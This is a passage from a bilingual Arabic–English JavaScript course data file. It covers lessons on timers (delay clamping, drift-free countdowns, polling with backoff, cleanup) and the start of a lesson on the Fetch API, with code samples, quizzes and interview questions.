          'في Node: `nextTick` له queue خاصة بتتنفذ قبل الـ Promise microtasks بعد كل operation. `queueMicrotask` بيستخدم نفس queue الـ Promises (موجود في الـ browser كمان). `setImmediate` macrotask بيتنفذ في الـ check phase بعد الـ I/O poll. في الـ browser مفيش `nextTick` ولا `setImmediate`.',
          'In Node, `nextTick` has its own queue that runs before promise microtasks after each operation. `queueMicrotask` uses the promise microtask queue (and exists in browsers too). `setImmediate` is a macrotask that runs in the check phase after the I/O poll. Browsers have neither `nextTick` nor `setImmediate`.',
        ),
        level: 'mid',
        kind: 'concept',
        mistakes: [t('إنك تقول إن `setImmediate` بيتنفذ "فورًا" قبل أي حاجة.', 'Claiming `setImmediate` runs "immediately" before everything else.')],
      },
    ],
    related: ['browser-promises', 'browser-async-await', 'browser-timers', 'browser-rendering', 'js-advanced-execution-context', 'node'],
    realWorld: [
      t('الـ frameworks (React، Vue، Angular signals) بتعمل batching للـ state updates في microtask عشان render واحد.', 'Frameworks (React, Vue, Angular signals) batch state updates in a microtask to render once.'),
      t('تقسيم الشغل التقيل (فلترة جدول فيه 100 ألف صف) بـ `scheduler.yield` لتحسين INP.', 'Chunking heavy work (filtering a 100k-row table) with `scheduler.yield` to improve INP.'),
      t('Debugging لمشاكل ترتيب زي "الـ state لسه ما اتحدثش" أو "الـ DOM لسه ما اترسمش" في الـ tests والـ UI.', 'Debugging ordering bugs such as "state not updated yet" or "DOM not painted yet" in tests and UI code.'),
    ],
  },

  // ───────────────────────────────────────────────────────────── timers
  {
    id: 'browser-timers',
    title: t('الـ Timers: setTimeout و setInterval', 'Timers: setTimeout and setInterval'),
    summary: t(
      'الـ timers بتشتغل إزاي بالظبط: التأخير الأدنى، الـ clamping، الـ throttling في الـ background، الـ drift في setInterval، وإزاي تكتب timer دقيق ونضيف.',
      'How timers really behave: minimum delay, clamping, background throttling, setInterval drift, and how to write an accurate, leak-free timer.',
    ),
    difficulty: 'intermediate',
    minutes: 16,
    group: ASYNC,
    prerequisites: ['browser-event-loop'],
    objectives: [
      t('تستخدم `setTimeout` و `setInterval` و `clearTimeout` و `clearInterval` صح', 'Use `setTimeout`, `setInterval`, `clearTimeout` and `clearInterval` correctly'),
      t('تفهم إن الـ delay هو **أقل** وقت مش وقت مضمون، وتعرف الـ clamping والـ throttling', 'Understand that the delay is a **minimum**, not a guarantee, and know about clamping and throttling'),
      t('تختار بين `setInterval` و recursive `setTimeout` و `requestAnimationFrame`', 'Choose between `setInterval`, recursive `setTimeout` and `requestAnimationFrame`'),
      t('تكتب countdown timer ما بيعملش drift وتنضف الـ timers عشان ما يحصلش memory leak', 'Write a drift-free countdown and clean up timers to avoid memory leaks'),
    ],
    sections: [
      sec('basics', t('الأساسيات', 'The basics'), [
        p(
          "الـ `setTimeout(fn, delay, ...args)` بيقول للـ browser: \"بعد `delay` ms على الأقل، حط `fn` في الـ task queue\". بيرجع **id** رقمي (في Node بيرجع object) تقدر تلغي بيه بـ `clearTimeout(id)`. الـ `setInterval` نفس الفكرة بس بيكرر كل `delay` لحد ما تعمل `clearInterval`.",
          "`setTimeout(fn, delay, ...args)` tells the browser: \"after at least `delay` ms, put `fn` in the task queue\". It returns a numeric **id** (an object in Node) that you can cancel with `clearTimeout(id)`. `setInterval` is the same idea but repeats every `delay` until you call `clearInterval`.",
        ),
        code('javascript', `
          const id = setTimeout((name, n) => {
            console.log(\`Hi \${name}, you have \${n} new messages\`);
          }, 1000, 'Mona', 3);

          const cancelBtn = document.querySelector('#cancel');
          cancelBtn.addEventListener('click', () => clearTimeout(id));

          let ticks = 0;
          const intervalId = setInterval(() => {
            ticks += 1;
            console.log('tick', ticks);
            if (ticks === 3) clearInterval(intervalId);
          }, 500);
        `, {
          notes: [
            [3, 'الـ arguments بعد الـ delay بتتبعت للـ callback. أنضف من إنك تعمل closure.', 'Arguments after the delay are passed to the callback, which can be cleaner than a closure.'],
            [6, 'لو المستخدم داس قبل الثانية، الـ callback مش هيتنفذ خالص. `clearTimeout` على id قديم أو `undefined` مش بيعمل error.', 'If the user clicks within a second, the callback never runs. `clearTimeout` on a stale or `undefined` id is a harmless no-op.'],
            [13, 'لازم توقف الـ interval بنفسك، وإلا هيفضل شغال طول عمر الصفحة.', 'You must stop the interval yourself, or it runs for the lifetime of the page.'],
          ],
          output: 'tick 1\ntick 2\ntick 3\nHi Mona, you have 3 new messages',
        }),
        mistake(
          "إنك تكتب `setTimeout(doThing(), 1000)`. ده بينفذ `doThing` **فورًا** ويبعت نتيجتها (غالبًا `undefined`) كـ callback. الصح `setTimeout(doThing, 1000)` أو `setTimeout(() => doThing(x), 1000)`.",
          "Writing `setTimeout(doThing(), 1000)`. That calls `doThing` **immediately** and passes its return value (usually `undefined`) as the callback. Correct: `setTimeout(doThing, 1000)` or `setTimeout(() => doThing(x), 1000)`.",
        ),
        warn(
          "الـ `setTimeout('alert(1)', 1000)` بـ string بيعمل `eval` للكود. ده legacy وخطر أمنيًا وبيتمنع بـ CSP. دايمًا ابعت function.",
          "`setTimeout('alert(1)', 1000)` with a string evaluates code like `eval`. It is legacy, a security risk and blocked by CSP. Always pass a function.",
        ),
        mistake(
          "إنك تعدي method كـ callback: `setTimeout(user.greet, 100)`. الـ `this` هيضيع (زي ما شفنا في [[js-advanced-this]]). استخدم `() => user.greet()` أو `user.greet.bind(user)`.",
          "Passing a method as the callback: `setTimeout(user.greet, 100)`. `this` is lost (see [[js-advanced-this]]). Use `() => user.greet()` or `user.greet.bind(user)`.",
        ),
      ]),

      sec('delay-is-minimum', t('الـ Delay هو الحد الأدنى مش ميعاد مضمون', 'The delay is a minimum, not a promise'), [
        p(
          "زي ما شفنا في [[browser-event-loop]]، لما الـ timer يخلص الـ callback بيتحط في الـ task queue، ومش هيتنفذ غير لما الـ stack يفضى والـ microtasks تخلص والـ tasks اللي قبله تخلص. فالتأخير الحقيقي = الـ delay + وقت الانتظار. وفيه كمان قواعد بيفرضها الـ browser:",
          "As we saw in [[browser-event-loop]], when the timer expires the callback is queued, and it only runs once the stack is empty, microtasks are drained and earlier tasks are done. So the real delay is the requested delay plus queueing time. Browsers also impose rules of their own:",
        ),
        table(
          [t('القاعدة', 'Rule'), t('التفاصيل', 'Details')],
          [t('الـ Nesting clamp', 'Nesting clamp'), t('بعد 5 مستويات timers متداخلة (timer بيعمل timer...) الـ HTML spec بيفرض أقل delay **4ms**.', 'After 5 levels of nested timers (a timer scheduling a timer…), the HTML spec enforces a minimum of **4 ms**.')],
          [t('الـ Background tabs', 'Background tabs'), t('الـ tabs المخفية الـ timers بتاعتها بتتنفذ مرة **كل ثانية** على الأكتر، و Chrome بيعمل *intensive throttling* لمرة كل دقيقة بعد 5 دقايق في بعض الحالات.', 'Hidden tabs run timers at most **once per second**, and Chrome applies *intensive throttling* (once per minute) after 5 minutes in some cases.')],
          [t('الـ Overflow', 'Overflow'), t('الـ delay بيتخزن كـ signed 32-bit. أي قيمة أكبر من `2147483647` (~24.8 يوم) بتتحول لـ 0 وبيتنفذ **فورًا**.', 'The delay is stored as a signed 32-bit integer. Anything above `2147483647` (~24.8 days) overflows to 0 and fires **immediately**.')],
          [t('الـ Battery / power saving', 'Battery / power saving'), t('الـ browsers ممكن تجمع الـ timers (timer coalescing) عشان توفر بطارية.', 'Browsers may coalesce timers to save battery.')],
        ),
        code('javascript', `
          let last = performance.now();
          let level = 0;

          function nest() {
            const now = performance.now();
            console.log(level, (now - last).toFixed(1) + ' ms');
            last = now;
            if (++level < 8) setTimeout(nest, 0);
          }
          setTimeout(nest, 0);
        `, {
          title: t('شوف الـ 4ms clamp بعينك', 'See the 4 ms clamp yourself'),
          notes: [[8, 'كل timer بيعمل التالي. بعد المستوى الخامس تقريبًا الفرق بيبقى ≥ 4ms.', 'Each timer schedules the next. From about the fifth level the gap becomes ≥ 4 ms.']],
          output: '0 1.2 ms\n1 0.3 ms\n2 0.2 ms\n3 0.3 ms\n4 4.4 ms\n5 4.2 ms\n6 4.3 ms\n7 4.1 ms   (exact values vary by browser)',
        }),
        mistake(
          "إنك تعمل reminder بعد 30 يوم بـ `setTimeout(fn, 30 * 24 * 3600 * 1000)`. الرقم أكبر من الحد فبيتنفذ فورًا. للحاجات الطويلة خزن الميعاد واعمل check دوري، أو خلي السيرفر هو اللي يعمل الـ scheduling.",
          "Scheduling a 30-day reminder with `setTimeout(fn, 30 * 24 * 3600 * 1000)`. The value exceeds the limit and fires immediately. For long schedules, store the due time and check periodically, or schedule on the server.",
        ),
      ]),

      sec('interval-vs-recursive', t('الـ setInterval مقابل الـ recursive setTimeout', 'setInterval versus recursive setTimeout'), [
        p(
          "الـ `setInterval(fn, 1000)` بيحاول يحط `fn` في الـ queue كل ثانية **من غير ما يهتم** fn خدت قد إيه. لو fn فيها `fetch` بياخد 3 ثواني، هتلاقي 3 طلبات شغالين مع بعض، وممكن الردود ترجع بترتيب غلط. الـ **recursive setTimeout** بيجدول المرة الجاية **بعد** ما المرة الحالية تخلص، فمفيش تداخل.",
          "`setInterval(fn, 1000)` tries to queue `fn` every second **regardless** of how long `fn` takes. If `fn` contains a `fetch` taking 3 seconds, three requests overlap and responses may arrive out of order. A **recursive setTimeout** schedules the next run **after** the current one finishes, so there is no overlap.",
        ),
        code('javascript', `
          // Risky: requests can overlap if the server is slow
          setInterval(async () => {
            const res = await fetch('/api/notifications');
            render(await res.json());
          }, 5000);

          // Safer polling: wait 5 s after each response
          async function poll(signal) {
            try {
              const res = await fetch('/api/notifications', { signal });
              render(await res.json());
            } catch (err) {
              if (err.name === 'AbortError') return;
              console.warn('poll failed', err);
            }
            if (!signal.aborted) setTimeout(() => poll(signal), 5000);
          }

          const controller = new AbortController();
          poll(controller.signal);
          // later: controller.abort();
        `, {
          notes: [
            [3, 'لو الـ request خد أكتر من 5 ثواني، الـ interval هيبدأ واحد تاني فوقه.', 'If the request takes over 5 s, the interval starts another on top of it.'],
            [16, 'الـ polling الجاي بيبدأ بعد ما الحالي يخلص (نجاح أو فشل)، والـ signal بيدينا طريقة نظيفة نوقف بيها.', 'The next poll starts after the current one finishes (success or failure), and the signal provides a clean stop.'],
          ],
        }),
        diagram(t(`
          sequenceDiagram
            participant I as setInterval 1s
            participant W as "الشغل: 1.5s"
            I->>W: "t=0 ابدأ"
            I->>W: "t=1 ابدأ تاني والأول لسه شغال"
            W-->>I: "t=1.5 الأول خلص"
            Note over I,W: "الـ recursive setTimeout: ابدأ ← خلص ← استنى 1s ← ابدأ"
        `, `
          sequenceDiagram
            participant I as setInterval 1s
            participant W as "Work: 1.5s"
            I->>W: "t=0 start"
            I->>W: "t=1 start again while first still running"
            W-->>I: "t=1.5 first finishes"
            Note over I,W: "Recursive setTimeout: start, finish, wait 1s, start"
        `)),
        table(
          [t('الأداة', 'Tool'), t('مناسبة لـ', 'Good for'), t('خلي بالك', 'Watch out')],
          ['`setInterval`', t('حاجات sync سريعة ومتكررة (ساعة على الشاشة)', 'Fast, synchronous repeated work (an on-screen clock)'), t('تداخل مع الشغل الـ async، drift', 'Overlap with async work, drift')],
          [t('recursive `setTimeout`', 'Recursive `setTimeout`'), t('polling، retries، backoff بيتغير', 'Polling, retries, variable backoff'), t('لازم شرط توقف واضح', 'Needs a clear stop condition')],
          ['`requestAnimationFrame`', t('animations وأي حاجة مرسومة على الشاشة', 'Animations and anything painted every frame'), t('بيقف في الـ tabs المخفية، مرة كل frame', 'Pauses in hidden tabs, once per frame')],
        ),
      ]),

      sec('drift', t('الـ Drift وإزاي تعمل Countdown دقيق', 'Drift and an accurate countdown'), [
        p(
          "لو عملت countdown بإنك تنقص 1 كل `setInterval(…, 1000)`، كل tick بيتأخر شوية (queueing، clamping، throttling)، والتأخير بيتراكم. بعد 10 دقايق ممكن تلاقي الـ timer متأخر ثواني، ولو الـ tab اتخبى ممكن يتأخر دقايق. الحل: **ما تعدش ticks**؛ احسب الوقت المتبقي من **ساعة حقيقية** (`Date.now()` أو `performance.now()`) في كل tick.",
          "If a countdown subtracts 1 on every `setInterval(…, 1000)`, each tick is slightly late (queueing, clamping, throttling) and the error accumulates. After 10 minutes the timer may be seconds behind, and minutes behind if the tab was hidden. The fix: **do not count ticks**; compute the remaining time from a **real clock** (`Date.now()` or `performance.now()`) on every tick.",
        ),
        code('javascript', `
          function startCountdown(seconds, onTick, onDone) {
            const endAt = Date.now() + seconds * 1000;
            let timer;

            function tick() {
              const remainingMs = Math.max(0, endAt - Date.now());
              onTick(Math.ceil(remainingMs / 1000));
              if (remainingMs === 0) return onDone();
              const msToNextSecond = remainingMs % 1000 || 1000;
              timer = setTimeout(tick, msToNextSecond);
            }

            tick();
            return () => clearTimeout(timer);
          }

          const stop = startCountdown(90, (s) => {
            document.title = \`\${Math.floor(s / 60)}:\${String(s % 60).padStart(2, '0')}\`;
          }, () => alert('Offer expired'));
        `, {
          title: t('Countdown بيصحح نفسه', 'A self-correcting countdown'),
          notes: [
            [2, 'بنثبت **ميعاد النهاية** مرة واحدة بدل ما نعد.', 'Fix the **end time** once instead of counting.'],
            [6, 'في كل tick بنحسب الباقي من الساعة الحقيقية، فأي تأخير في tick ما بيتراكمش.', 'Each tick computes the remainder from the real clock, so a late tick never accumulates error.'],
            [9, 'بنجدول الـ tick الجاي على أول الثانية الجاية بالظبط، مش بعد 1000ms ثابتة.', 'Schedule the next tick at the start of the next whole second, not a fixed 1000 ms.'],
            [14, 'بنرجع function للإلغاء، نفس الـ pattern اللي بتستخدمه في الـ cleanup.', 'Return a cancel function, the same pattern used for cleanup.'],
          ],
        }),
        tip(
          "لو الـ tab رجع من الخلفية بعد دقيقتين، الـ countdown ده هيقفز للرقم الصح فورًا. ولو محتاج تعرف إن الـ tab رجع، اسمع لـ `visibilitychange` على `document`.",
          "If the tab returns from the background after two minutes, this countdown jumps straight to the correct value. To react when the tab becomes visible again, listen for `visibilitychange` on `document`.",
        ),
        info(
          "`Date.now()` بيتأثر لو المستخدم غير ساعة الجهاز. للقياسات الدقيقة (مدة animation، benchmark) استخدم `performance.now()` لأنه monotonic ومش بيرجع لورا.",
          "`Date.now()` changes if the user adjusts the system clock. For precise measurements (animation durations, benchmarks) use `performance.now()`, which is monotonic and never goes backwards.",
        ),
      ]),

      sec('cleanup', t('التنضيف: الـ Timers والـ Memory Leaks', 'Cleanup: timers and memory leaks'), [
        p(
          "الـ timer النشط بيمسك reference للـ callback، والـ callback بيمسك (بالـ closure) كل اللي بيستخدمه: DOM nodes، data كبيرة، components. لو الـ component اتشال من الصفحة والـ interval لسه شغال، كل ده **مش هيتمسح من الذاكرة** (شوف [[js-advanced-memory]]) وكمان الكود هيحاول يعدل DOM مش موجود.",
          "An active timer holds a reference to its callback, and the callback holds (through its closure) everything it uses: DOM nodes, large data, components. If a component is removed while its interval is still running, none of that can be **garbage-collected** (see [[js-advanced-memory]]), and the code keeps updating DOM that no longer exists.",
        ),
        code('javascript', `
          function mountClock(el) {
            const id = setInterval(() => {
              el.textContent = new Date().toLocaleTimeString('ar-EG');
            }, 1000);
            return function unmount() {
              clearInterval(id);
              el.remove();
            };
          }

          const unmount = mountClock(document.querySelector('#clock'));
          // when navigating away in a SPA:
          unmount();
        `, {
          notes: [
            [5, 'كل mount لازم يرجع unmount. ده بالظبط اللي بيعمله الـ cleanup في `useEffect` في React أو `DestroyRef` في Angular.', 'Every mount returns an unmount. That is exactly what `useEffect` cleanup in React or `DestroyRef` in Angular does.'],
          ],
        }),
        best(
          "أي `setInterval` أو timer طويل لازم يبقى ليه مكان واضح بيتلغي فيه. في الـ SPA ده بيبقى جوه الـ lifecycle بتاع الـ component.",
          "Every `setInterval` or long timer needs an obvious place where it is cancelled. In a SPA that belongs in the component lifecycle.",
        ),
        best(
          "للـ animations استخدم `requestAnimationFrame` أو CSS transitions، مش `setInterval(…, 16)`. الـ rAF متزامن مع الشاشة وبيوقف لوحده في الخلفية فبيوفر بطارية.",
          "For animations use `requestAnimationFrame` or CSS transitions, not `setInterval(…, 16)`. rAF is synchronised with the display and pauses automatically in the background, saving battery.",
        ),
        info(
          "الـ debounce والـ throttle (اللي هنشوفهم في [[browser-debounce-throttle]]) مبنيين على `setTimeout` و `clearTimeout` بالظبط.",
          "Debounce and throttle (covered in [[browser-debounce-throttle]]) are built from exactly `setTimeout` and `clearTimeout`.",
        ),
      ]),
    ],
    quiz: [
      {
        q: t('`setTimeout(fn, 100)` معناها إيه بالظبط؟', 'What does `setTimeout(fn, 100)` guarantee?'),
        options: [t('fn هتتنفذ بعد 100ms بالظبط', 'fn runs exactly 100 ms later'), t('fn هتتنفذ بعد 100ms على الأقل', 'fn runs no sooner than 100 ms later'), t('fn هتتنفذ في خلال 100ms', 'fn runs within 100 ms'), t('fn هتتنفذ بعد 100 frame', 'fn runs after 100 frames')],
        answer: 1,
        explanation: t('الـ delay حد أدنى؛ الـ callback لازم يستنى الـ stack والـ queue.', 'The delay is a minimum; the callback must wait for the stack and the queue.'),
        difficulty: 'beginner',
      },
      {
        q: t('ليه الـ polling بـ `setInterval` + `await fetch` ممكن يعمل مشاكل؟', 'Why can polling with `setInterval` + `await fetch` cause problems?'),
        options: [t('لأن setInterval ما بيقبلش async functions', 'setInterval rejects async functions'), t('لأن الطلبات ممكن تتداخل وترجع بترتيب غلط لو السيرفر بطيء', 'Requests can overlap and resolve out of order if the server is slow'), t('لأنه بيوقف الـ event loop', 'It blocks the event loop'), t('لأن fetch مش شغال جوه timers', 'fetch does not work inside timers')],
        answer: 1,
        explanation: t('الـ interval مش بيستنى الـ Promise. استخدم recursive setTimeout.', 'The interval does not wait for the promise. Use a recursive setTimeout.'),
        difficulty: 'intermediate',
      },
      {
        q: t('إيه اللي يحصل مع `setTimeout(fn, 3_000_000_000)`؟', 'What happens with `setTimeout(fn, 3_000_000_000)`?'),
        options: [t('fn بتتنفذ بعد ~35 يوم', 'fn runs after ~35 days'), t('error', 'An error is thrown'), t('fn بتتنفذ فورًا تقريبًا بسبب الـ overflow', 'fn runs almost immediately due to overflow'), t('fn مش بتتنفذ أبدًا', 'fn never runs')],
        answer: 2,
        explanation: t('الرقم أكبر من 2^31-1 فبيتحول لـ 0.', 'The value exceeds 2^31-1 and is treated as 0.'),
        difficulty: 'advanced',
      },
      {
        q: t('إيه أحسن طريقة لـ countdown دقيق؟', 'What is the best approach for an accurate countdown?'),
        options: [t('ننقص 1 كل setInterval 1000', 'Subtract 1 on every 1000 ms interval'), t('نحسب الباقي من وقت نهاية ثابت في كل tick', 'Compute the remainder from a fixed end time on every tick'), t('setInterval بـ 999 عشان نعوض التأخير', 'Use a 999 ms interval to compensate'), t('while loop', 'A while loop')],
        answer: 1,
        explanation: t('الحساب من الساعة الحقيقية بيمنع تراكم الـ drift والـ throttling.', 'Computing from a real clock prevents drift and throttling errors from accumulating.'),
        difficulty: 'intermediate',
      },
    ],
    exercises: [
      {
        title: t('Polling مع exponential backoff', 'Polling with exponential backoff'),
        difficulty: 'intermediate',
        requirements: [
          t('`startPolling(url, onData)` بتعمل fetch كل 3 ثواني بعد كل نجاح.', '`startPolling(url, onData)` fetches every 3 s after each success.'),
          t('لو حصل فشل، التأخير يتضاعف (3، 6، 12...) لحد أقصى 60 ثانية، ويرجع 3 بعد أول نجاح.', 'On failure the delay doubles (3, 6, 12…) up to 60 s, and resets to 3 s after a success.'),
          t('ترجع function `stop` بتلغي الـ timer والـ request الحالي.', 'Return a `stop` function that cancels both the timer and the in-flight request.'),
        ],
        hints: [t('recursive setTimeout + AbortController.', 'Recursive setTimeout + AbortController.')],
        solution: {
          lang: 'javascript',
          code: `
function startPolling(url, onData, { base = 3000, max = 60000 } = {}) {
  const controller = new AbortController();
  let delay = base;
  let timer;

  async function run() {
    try {
      const res = await fetch(url, { signal: controller.signal });
      if (!res.ok) throw new Error('HTTP ' + res.status);
      onData(await res.json());
      delay = base;
    } catch (err) {
      if (controller.signal.aborted) return;
      delay = Math.min(delay * 2, max);
      console.warn(\`poll failed, retrying in \${delay / 1000}s\`, err.message);
    }
    timer = setTimeout(run, delay);
  }

  run();
  return function stop() {
    clearTimeout(timer);
    controller.abort();
  };
}
`,
        },
        explanation: t(
          'الـ recursive setTimeout بيضمن إن مفيش طلبين مع بعض، والـ backoff بيقلل الضغط على سيرفر واقع. الـ stop بتلغي الاتنين: الـ timer الجاي والطلب الحالي.',
          'Recursive setTimeout guarantees no overlapping requests, and backoff eases pressure on a failing server. `stop` cancels both the next timer and the in-flight request.',
        ),
      },
    ],
    interview: [
      {
        q: t('ليه `setTimeout(fn, 0)` مش بيتنفذ فورًا؟', 'Why does `setTimeout(fn, 0)` not run immediately?'),
        a: t(
          'لأنه بيحط الـ callback في الـ task queue، والـ event loop مش هياخده غير لما الكود الـ sync الحالي يخلص وكل الـ microtasks تتفضى والـ tasks اللي قبله تتنفذ. وكمان ممكن يتعمله clamp لـ 4ms لو nested، أو throttle لثانية في tab مخفي.',
          'It queues the callback as a task, and the event loop only picks it up after the current synchronous code finishes, all microtasks drain and earlier tasks run. It may also be clamped to 4 ms when nested, or throttled to 1 s in a hidden tab.',
        ),
        level: 'junior',
        kind: 'concept',
      },
      {
        q: t('عندك countdown لعرض بيخلص، والمستخدمين بيشتكوا إنه بيتأخر لما يرجعوا للـ tab. ليه وإزاي تصلحه؟', 'An offer countdown lags when users return to the tab. Why, and how do you fix it?'),
        a: t(
          'الكود غالبًا بينقص counter في كل tick. في الـ tab المخفي الـ browser بيعمل throttle للـ timers فبتضيع ticks. الحل إني أخزن `endAt` وأحسب `endAt - Date.now()` في كل tick، وأعمل re-render على `visibilitychange`. والأهم إن ميعاد انتهاء العرض الحقيقي لازم يتتشيك على السيرفر، مش في الـ browser.',
          'The code probably decrements a counter each tick. In a hidden tab the browser throttles timers, so ticks are lost. Store `endAt` and compute `endAt - Date.now()` on every tick, re-rendering on `visibilitychange`. Crucially, the real offer expiry must be enforced on the server, not in the browser.',
        ),
        level: 'mid',
        kind: 'debugging',
        followUps: [t('ليه `performance.now()` أحسن من `Date.now()` للقياس؟', 'Why is `performance.now()` better than `Date.now()` for measurement?')],
      },
      {
        q: t('اكتب `setInterval` باستخدام `setTimeout` بس.', 'Implement `setInterval` using only `setTimeout`.'),
        a: t(
          'function بتجدول نفسها وبترجع function للإلغاء. الفرق إن المرة الجاية بتتحسب بعد ما الـ callback يخلص.',
          'A function that reschedules itself and returns a cancel function. The difference is that the next run is scheduled after the callback finishes.',
        ),
        level: 'mid',
        kind: 'coding',
        code: { lang: 'javascript', code: 'function interval(fn, ms) {\n  let id;\n  const loop = () => { fn(); id = setTimeout(loop, ms); };\n  id = setTimeout(loop, ms);\n  return () => clearTimeout(id);\n}' },
      },
    ],
    related: ['browser-event-loop', 'browser-debounce-throttle', 'browser-rendering', 'js-advanced-closures', 'js-advanced-memory'],
    realWorld: [
      t('Countdown للعروض و OTP resend timers.', 'Offer countdowns and OTP resend timers.'),
      t('Polling للـ notifications أو حالة order مع backoff.', 'Polling notifications or order status with backoff.'),
      t('Auto-save للـ drafts كل كام ثانية، و session timeout warnings.', 'Auto-saving drafts every few seconds and session-timeout warnings.'),
    ],
  },

  // ───────────────────────────────────────────────────────────── fetch + AbortController
  {
    id: 'browser-fetch',
    title: t('الـ Fetch API والـ AbortController', 'The Fetch API and AbortController'),
    summary: t(
      'إزاي تكلم APIs من الـ browser بـ `fetch`: الـ Request والـ Response، الـ errors اللي `fetch` مش بيرميها، الـ JSON والـ FormData، والإلغاء والـ timeouts بـ `AbortController`.',
      'How to call APIs from the browser with `fetch`: requests and responses, the errors `fetch` does not throw, JSON and FormData, and cancellation and timeouts with `AbortController`.',
    ),
    difficulty: 'intermediate',
    minutes: 22,
    group: t('الـ Browser APIs', 'Browser APIs'),
    prerequisites: ['browser-async-await', 'browser-promise-combinators'],
    objectives: [
      t('تبعت GET و POST بـ `fetch` وتقرا الـ response كـ JSON أو text أو blob', 'Send GET and POST requests with `fetch` and read responses as JSON, text or blobs'),
      t('تفهم إن `fetch` ما بيعملش reject على 404/500 وتتعامل مع `response.ok`', 'Understand that `fetch` does not reject on 404/500 and handle `response.ok`'),
      t('تلغي requests بـ `AbortController` وتعمل timeouts بـ `AbortSignal.timeout`', 'Cancel requests with `AbortController` and add timeouts with `AbortSignal.timeout`'),
      t('تحل مشكلة الـ race condition في البحث بإلغاء الطلب القديم', 'Fix search race conditions by aborting the stale request'),
      t('تبني API client صغير بيوحد الـ error handling', 'Build a small API client with unified error handling'),
    ],
    sections: [
      sec('basics', t('أول Request', 'Your first request'), [
        p(
          "الـ `fetch(url, options?)` هي الطريقة الحديثة لعمل HTTP requests من الـ browser (وموجودة كمان في Node 18+). بترجع **Promise بـ `Response`** أول ما الـ headers توصل، والـ body نفسه بتقراه بعدين بـ method تانية بترجع Promise برضه. يعني دايمًا فيه **await اتنين**: واحد للـ response وواحد للـ body. لو محتاج تفتكر الـ HTTP نفسه (methods، status codes، headers) ارجع لـ [[http|موديول HTTP]].",
          "`fetch(url, options?)` is the modern way to make HTTP requests from the browser (and also available in Node 18+). It returns a **promise of a `Response`** as soon as the headers arrive; you read the body afterwards with another method that also returns a promise. So there are always **two awaits**: one for the response, one for the body. For HTTP itself (methods, status codes, headers) see the [[http|HTTP module]].",
        ),
        code('javascript', `
          const res = await fetch('https://api.example.com/products/42');
          console.log(res.status, res.ok, res.headers.get('content-type'));

          const product = await res.json();
          console.log(product.name);
        `, {
          notes: [
            [1, 'الـ default method هو `GET`. الـ Promise بيتحسم لما الـ status والـ headers يوصلوا.', 'The default method is `GET`. The promise settles when status and headers arrive.'],
            [2, '`ok` بتبقى `true` لو الـ status بين 200 و 299.', '`ok` is `true` when the status is 200–299.'],
            [4, '`json()` بيقرا الـ stream كله ويعمل `JSON.parse`. ممكن يرمي لو الـ body مش JSON صالح.', '`json()` reads the whole stream and runs `JSON.parse`. It throws if the body is not valid JSON.'],
          ],
          output: "200 true application/json\nWireless Headphones",
        }),
        table(
          [t('الـ Method', 'Method'), t('بيرجع', 'Returns'), t('استخدمه لـ', 'Use for')],
          ['`res.json()`', 'Promise<any>', t('APIs بترجع JSON', 'JSON APIs')],
          ['`res.text()`', 'Promise<string>', t('HTML، CSV، رسايل errors', 'HTML, CSV, error messages')],
          ['`res.blob()`', 'Promise<Blob>', t('صور وملفات للتحميل', 'Images and downloadable files')],
          ['`res.arrayBuffer()`', 'Promise<ArrayBuffer>', t('binary data', 'Binary data')],
          ['`res.formData()`', 'Promise<FormData>', t('نادر في الـ client', 'Rare on the client')],
          ['`res.body`', 'ReadableStream', t('streaming وقراءة progress', 'Streaming and progress')],
        ),
        warn(
          "الـ body بيتقري **مرة واحدة بس**. لو عملت `await res.text()` وبعدين `await res.json()` هتاخد `TypeError: body used already`. لو محتاج تقراه مرتين اعمل `res.clone()` الأول.",
          "The body can be read **only once**. Calling `await res.text()` then `await res.json()` throws `TypeError: body used already`. If you need it twice, call `res.clone()` first.",
        ),
      ]),

      sec('errors', t('الـ fetch مش بيرمي error على 404 و 500', 'fetch does not throw on 404 or 500'), [
        p(
          "دي أشهر غلطة. الـ Promise بتاع `fetch` بيعمل **reject بس لما الـ request يفشل على مستوى الشبكة**: مفيش نت، DNS فشل، CORS اتمنع، أو اتعمل abort. لكن لو السيرفر رد بـ 404 أو 500، ده بالنسبة لـ `fetch` **نجاح**: وصلك رد. إنت اللي لازم تتشيك على `res.ok`.",
          "This is the most famous pitfall. The `fetch` promise **rejects only when the request fails at the network level**: no connection, DNS failure, CORS blocked, or aborted. If the server answers 404 or 500, that is a **success** as far as `fetch` is concerned: a response arrived. Checking `res.ok` is your job.",
        ),
        code('javascript', `
          // Wrong: a 500 page reaches res.json() and blows up with a confusing SyntaxError
          const data = await (await fetch('/api/orders')).json();

          // Right
          const res = await fetch('/api/orders');
          if (!res.ok) {
            const body = await res.text();
            throw new Error(\`GET /api/orders failed: \${res.status} \${body.slice(0, 200)}\`);
          }
          const orders = await res.json();
        `, {
          notes: [
            [2, 'لو السيرفر رجع صفحة HTML للـ error، الـ `json()` هيرمي `SyntaxError: Unexpected token <` ويخبي السبب الحقيقي.', 'If the server returns an HTML error page, `json()` throws `SyntaxError: Unexpected token <`, hiding the real cause.'],
            [6, 'بنتشيك على `ok` ونقرا الـ body كـ text عشان الـ error message تبقى مفيدة.', 'Check `ok` and read the body as text to produce a useful error message.'],
          ],
        }),
        table(
          [t('الموقف', 'Situation'), t('الـ fetch Promise', 'fetch promise'), t('تعرفه إزاي', 'How to detect')],
          [t('200-299', '200–299'), t('fulfilled، `ok: true`', 'Fulfilled, `ok: true`'), '`res.ok`'],
          [t('404، 401، 500…', '404, 401, 500…'), t('fulfilled، `ok: false`', 'Fulfilled, `ok: false`'), '`res.status`'],
          [t('مفيش نت / DNS / CORS', 'Offline / DNS / CORS'), t('rejected', 'Rejected'), '`TypeError`'],
          [t('اتعمل abort', 'Aborted'), t('rejected', 'Rejected'), "`err.name === 'AbortError'`"],
          [t('`AbortSignal.timeout`', '`AbortSignal.timeout`'), t('rejected', 'Rejected'), "`err.name === 'TimeoutError'`"],
        ),
        info(
          "لما الـ CORS يمنع request، الـ browser **مش بيقولك السبب** في الـ JS (بس `TypeError: Failed to fetch`)، والتفاصيل بتظهر في الـ console بس. ده مقصود لأسباب أمنية. شرح الـ CORS نفسه في [[http]].",
          "When CORS blocks a request, the browser **does not tell your JS why** (just `TypeError: Failed to fetch`); details appear only in the console. This is deliberate for security. CORS itself is covered in [[http]].",
        ),
      ]),

      sec('sending-data', t('بعت Data: JSON و FormData و Headers', 'Sending data: JSON, FormData and headers'), [
        code('javascript', `
          const res = await fetch('/api/orders', {
            method: 'POST',
            headers: {
              'Content-Type': 'application/json',
              Authorization: \`Bearer \${token}\`,
            },
            body: JSON.stringify({ productId: 42, qty: 2 }),
          });
